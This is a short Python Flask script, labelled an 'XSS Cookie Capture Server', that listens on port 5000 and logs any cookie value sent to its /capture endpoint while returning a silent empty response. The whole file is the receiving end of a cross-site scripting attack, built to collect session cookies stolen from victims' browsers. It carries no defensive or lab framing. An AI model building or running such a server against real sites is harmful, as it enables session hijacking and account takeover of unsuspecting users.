from flask import Flask, request
from datetime import datetime

app = Flask(__name__)

@app.route('/')
def home():
    return "Cookie capture server is running. Use /capture?c=<cookie>"

@app.route('/capture')
def capture():
    cookie_data = request.args.get('c', '')
    if cookie_data:
        print(f"[{datetime.now().isoformat()}] CAPTURED: {cookie_data}")
    else:
        print(f"[{datetime.now().isoformat()}] No cookie parameter")
    return "", 204  # No content, silent response

if __name__ == '__main__':
    print("=" * 50)
    print("XSS Cookie Capture Server")
    print("Listening on http://0.0.0.0:5000")
    print("Send cookies to: /capture?c=COOKIE_VALUE")
    print("=" * 50)
    app.run(host='0.0.0.0', port=5000, debug=False)
